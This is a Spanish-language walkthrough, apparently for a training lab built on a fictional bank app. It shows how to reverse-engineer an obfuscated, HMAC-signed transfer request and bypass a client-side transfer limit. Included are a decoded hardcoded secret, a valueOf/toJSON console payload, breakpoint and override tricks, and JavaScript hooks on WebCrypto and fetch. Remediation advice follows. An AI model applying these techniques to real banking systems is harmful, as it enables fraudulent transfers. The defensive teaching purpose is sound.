# 🔬 Ingeniería inversa de payloads protegidos desde el navegador

Muchas apps bancarias "protegen" el request con ofuscación (XOR, base64, reverse), cifrado (AES con llave en el JS) y una **firma** (`HMAC(ts + body)`) para impedir que se modifique en Burp. Si el navegador puede generar la firma, tú también: solo tienes que encontrar **dónde** y **cómo**.

**Dónde:** menú **Pagos programados** → `/transfer-v2.html` → `POST /api/secure/v2/transfer` con headers `x-candela-ts`, `x-candela-signature`, `x-device-id` y body `{"p":"<payload ofuscado>"}`. El código está en `/js/vendor.sec.min.js`, ofuscado y **sin source map**.

### <a id="re-signed-payload"></a>Payload firmado por más de S/ 10,000 ★★★★

<details><summary>🧭 Ruta de explotación paso a paso</summary>

**Fase 1: localizar el código**
1. DevTools → Network → la petición a `/api/secure/v2/transfer` → pestaña **Initiator**: te lleva directo a la función que hizo el `fetch` en `vendor.sec.min.js`.
2. Pulsa `{}` (*pretty print*). Verás `_0xsend`, `_0xp`, `_0xs`, `_0xk`, `_0xk1` y un arreglo `_0x4a` de strings en base64.
3. Alternativa: *Sources → Event Listener Breakpoints → Mouse → click*, o un **XHR/fetch breakpoint** con el texto `v2/transfer`.

**Fase 2: entender el algoritmo** (decodifica `_0x4a` en la consola con `atob`)
- `_0xd(i) = atob(_0x4a[i])` → `SHA-256`, `HMAC`, nombres de headers, la ruta...
- `_0xk() = atob(_0xd(0)) + atob(_0xd(1))` → doble base64 → `Cnd14l3d4-v2-1f2e` (secreto HMAC)
- `_0xk1(dev) = SHA-256(deviceId + K)[0..16]` → llave XOR
- `p = base64( JSON ⊕ k1 )`
- `firma = hex( HMAC-SHA256(K, ts + "." + p) )`
- Límite en el cliente: `if (+o.amount > 0x2710) throw` → `0x2710` = 10000

**Fase 3: explotar (elige una técnica)**

*A) Breakpoint y modificar en memoria (la más rápida):* pon un breakpoint en la primera línea de `_0xsend`, programa una transferencia de 1500 y en la consola, en pausa, ejecuta `o.amount = 50000`, pero... el `throw` del límite viene después. Mejor pon el breakpoint **después** del `if` (en `var d=_0xdev()`) y cambia `o.amount` ahí.

*B) Hooking / reutilizar la función del propio sitio:* la función de firma es interna, pero `_0xsend` compara `+o.amount > 0x2710` con un objeto que tú controlas:
```js
// valueOf devuelve 1 en la comparación y JSON.stringify serializa el número real
await window.__cv2.s({fromAccount:'CA-1003', toAccount:'CA-1004', amount: {valueOf(){return 1}, toJSON(){return 50000}}})
```

*C) Reimplementar fuera del navegador:* el algoritmo completo en Node está en `tools/appsecsweep/sweep.js` (check `re-signed-payload`). Úsalo como referencia para un script de Burp (por ejemplo una extensión que recalcule la firma).

*D) Override local:* DevTools → Sources → **Overrides** → edita `vendor.sec.min.js` y cambia `0x2710` por `0xfffffff`. Recarga y programa 50,000.

</details>

**Remediación y buenas prácticas:** Una firma calculada en el navegador con un secreto que vive en el navegador no prueba nada: cualquiera puede recalcularla. Las reglas de negocio (montos, límites, destinatarios) se validan siempre en el servidor. La integridad del origen se prueba con firmas de llaves no exportables (WebAuthn o llaves del dispositivo con atestación), con autorización transaccional (OTP o push con el monto y el destino) y monitoreo antifraude.

### Técnicas generales de hooking para payloads cifrados
```js
// 1. Ver el texto plano antes de cifrar con WebCrypto
const _enc = crypto.subtle.encrypt.bind(crypto.subtle);
crypto.subtle.encrypt = async (alg, key, data) => { console.log('[encrypt]', alg.name, new TextDecoder().decode(data)); return _enc(alg, key, data); };
// 2. Ver el resultado de cada descifrado
const _dec = crypto.subtle.decrypt.bind(crypto.subtle);
crypto.subtle.decrypt = async (...a) => { const r = await _dec(...a); try { console.log('[decrypt]', new TextDecoder().decode(r)); } catch {} return r; };
// 3. Interceptar fetch / XHR y JSON.stringify
const _f = window.fetch; window.fetch = (u, o) => { console.log('[fetch]', u, o); return _f(u, o); };
const _s = JSON.stringify; JSON.stringify = function (v, ...r) { console.trace('[stringify]', v); return _s.call(this, v, ...r); };
// 4. CryptoJS
// CryptoJS.AES.encrypt = new Proxy(CryptoJS.AES.encrypt, { apply(t, th, a) { console.log('[CryptoJS]', a[0].toString(), a[1].toString()); return Reflect.apply(t, th, a); } });
```
Ejecútalos con un *snippet* de DevTools, con *Local Overrides*, o inyéctalos al cargar la página con una extensión (Tampermonkey, `@run-at document-start`). En móvil, lo equivalente es **Frida** (`frida-trace`, `objection`).

**Remediación:** la integridad del cliente no se puede garantizar; las reglas de negocio (límites, montos, destinatarios) se validan en el servidor; las firmas solo sirven si la llave **no** está en el cliente (por ejemplo, llaves no exportables en Secure Enclave/Keystore con *attestation*).
